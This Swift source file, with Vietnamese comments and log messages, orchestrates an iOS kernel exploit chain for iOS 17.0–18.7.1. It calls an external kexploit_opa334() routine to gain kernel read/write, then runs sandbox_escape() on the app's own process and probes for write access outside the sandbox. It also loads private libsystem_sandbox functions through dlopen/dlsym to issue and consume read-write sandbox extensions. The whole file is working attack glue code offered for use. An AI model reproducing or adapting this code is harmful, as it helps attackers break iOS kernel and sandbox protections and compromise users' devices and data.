import Foundation
import Darwin

func sandbox_extension_consume(_ token: String) -> Int64? {
    typealias Fn = @convention(c) (UnsafePointer<CChar>?) -> Int64
    guard let lib = dlopen("/usr/lib/system/libsystem_sandbox.dylib", RTLD_NOW) else { return nil }
    defer { dlclose(lib) }
    guard let sym = dlsym(lib, "sandbox_extension_consume") else { return nil }
    let fn = unsafeBitCast(sym, to: Fn.self)
    return fn(token)
}

func sandbox_extension_issue_file(path: String) -> String? {
    typealias Fn = @convention(c) (UnsafePointer<CChar>?, UnsafePointer<CChar>?, Int32, Int32) -> UnsafeMutablePointer<CChar>?
    guard let lib = dlopen("/usr/lib/system/libsystem_sandbox.dylib", RTLD_NOW) else { return nil }
    defer { dlclose(lib) }
    guard let sym = dlsym(lib, "sandbox_extension_issue_file") else { return nil }
    let fn = unsafeBitCast(sym, to: Fn.self)
    guard let ptr = fn("com.apple.app-sandbox.read-write", path, 0, 0) else { return nil }
    defer { free(ptr) }
    return String(cString: ptr)
}

// MARK: - Kernel exploit (iOS 17.0 – 18.7.1)
//
// Luồng lấy quyền ghi của nhánh iOS 17–18 (ghép từ nguồn 3105):
//   STAGE 1: kexploit_opa334()  -> kernel read/write
//   STAGE 2: sandbox_escape()   -> đọc/ghi được ngoài sandbox
//
// iOS 26+ thì bắt buộc escape sandbox mới ghi được; 17–18 chỉ cần kernel R/W là đủ.

enum KernelExploit {

    /// Có cần escape sandbox không (chỉ iOS 26 trở lên).
    static var requiresSandboxEscape: Bool {
        let major = ProcessInfo.processInfo.operatingSystemVersion.majorVersion
        return ExploitSupportPolicy.requiresSandboxEscape(major: major)
    }

    /// Bản iOS này có đi được nhánh kernel exploit không.
    static func isApplicable(major: Int, minor: Int, patch: Int, build: String) -> Bool {
        return ExploitSupportPolicy.isVerified(major: major, minor: minor, patch: patch, build: build)
    }

    /// Đã thật sự có quyền ghi ngoài sandbox chưa.
    /// Probe này (bên C) tạo/ghi/đọc/xoá file thật trong 2 thư mục chỉ mở được
    /// sau khi escape — không dựa vào "/var/mobile" để tránh báo dương tính giả.
    static func hasSandboxAccess() -> Bool {
#if targetEnvironment(simulator)
        return ProcessInfo.processInfo.arguments.contains("--simulate-access")
#else
        return sandbox_access_is_active() == 1
#endif
    }

    /// Chạy cả chuỗi exploit. Phải gọi ở luồng nền (nặng, 10–30 giây, máy có thể khựng).
    /// Trả về true khi đã có kernel R/W (iOS 18.x) hoặc escape sandbox xong (iOS 26+).
    static func run() -> Bool {
#if targetEnvironment(simulator)
        log("kexploit: không chạy trên Simulator — cần máy thật trong dải hỗ trợ")
        return false
#else
        log("kexploit: ===== BƯỚC 1/2: kernel r/w (kexploit_opa334) =====")
        log("kexploit: bắt đầu… (10–30 giây, máy có thể khựng)")
        let ret = kexploit_opa334()
        guard ret == 0 else {
            log("kexploit: THẤT BẠI — kexploit_opa334 trả về \(ret)")
            log("kexploit: thường do: bản iOS ngoài dải, sai offset SoC, hoặc thua race")
            return false
        }
        log("kexploit: OK — đã có kernel read/write")

        log("kexploit: ===== BƯỚC 2/2: escape sandbox =====")
        let selfProc = proc_self()
        log("kexploit: self_proc=0x\(String(selfProc, radix: 16))")
        guard selfProc != 0 else {
            log("kexploit: THẤT BẠI — proc_self() trả về 0")
            return false
        }

        let sbxRet = sandbox_escape(selfProc)
        let version = ProcessInfo.processInfo.operatingSystemVersion

        if sbxRet == 0, hasSandboxAccess() {
            log("kexploit: OK — đã escape sandbox (đọc/ghi file ngoài app)")
            log("kexploit: ===== XONG — sandbox access đang bật =====")
            return true
        }

        // iOS < 26: chỉ cần kernel R/W là đủ (duyệt file đi đường LSApplicationWorkspace + inode walk).
        if version.majorVersion < 26 {
            log("kexploit: sandbox_escape trả về \(sbxRet) — vẫn dùng kernel R/W (iOS \(version.majorVersion))")
            log("kexploit: ===== XONG — kernel access đang bật (iOS \(version.majorVersion)) =====")
            return true
        }

        if sbxRet != 0 {
            log("kexploit: THẤT BẠI — sandbox_escape trả về \(sbxRet) (walk ucred/ext_set hoặc patch lỗi)")
        } else {
            log("kexploit: THẤT BẠI — escape báo thành công nhưng probe ghi ngoài sandbox không qua")
        }
        return false
#endif
    }
}
